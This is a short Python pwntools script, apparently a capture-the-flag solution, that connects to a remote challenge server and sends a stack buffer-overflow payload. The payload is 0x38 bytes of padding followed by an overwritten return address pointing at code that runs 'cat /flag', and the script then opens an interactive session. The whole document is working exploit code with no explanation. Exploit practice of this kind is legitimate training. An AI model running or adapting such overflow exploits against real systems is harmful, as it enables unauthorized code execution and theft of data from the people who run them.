from pwn import *
context(log_level = 'debug')
q = remote('node4.anna.nssnode.cn', 27144)
# .text:00000000004006BE                 mov     edi, offset command ; "cat /flag"

payload = b'a' * (0x30 + 0x8) + p64(0x4006BE)
q.sendline(payload)

q.interactive()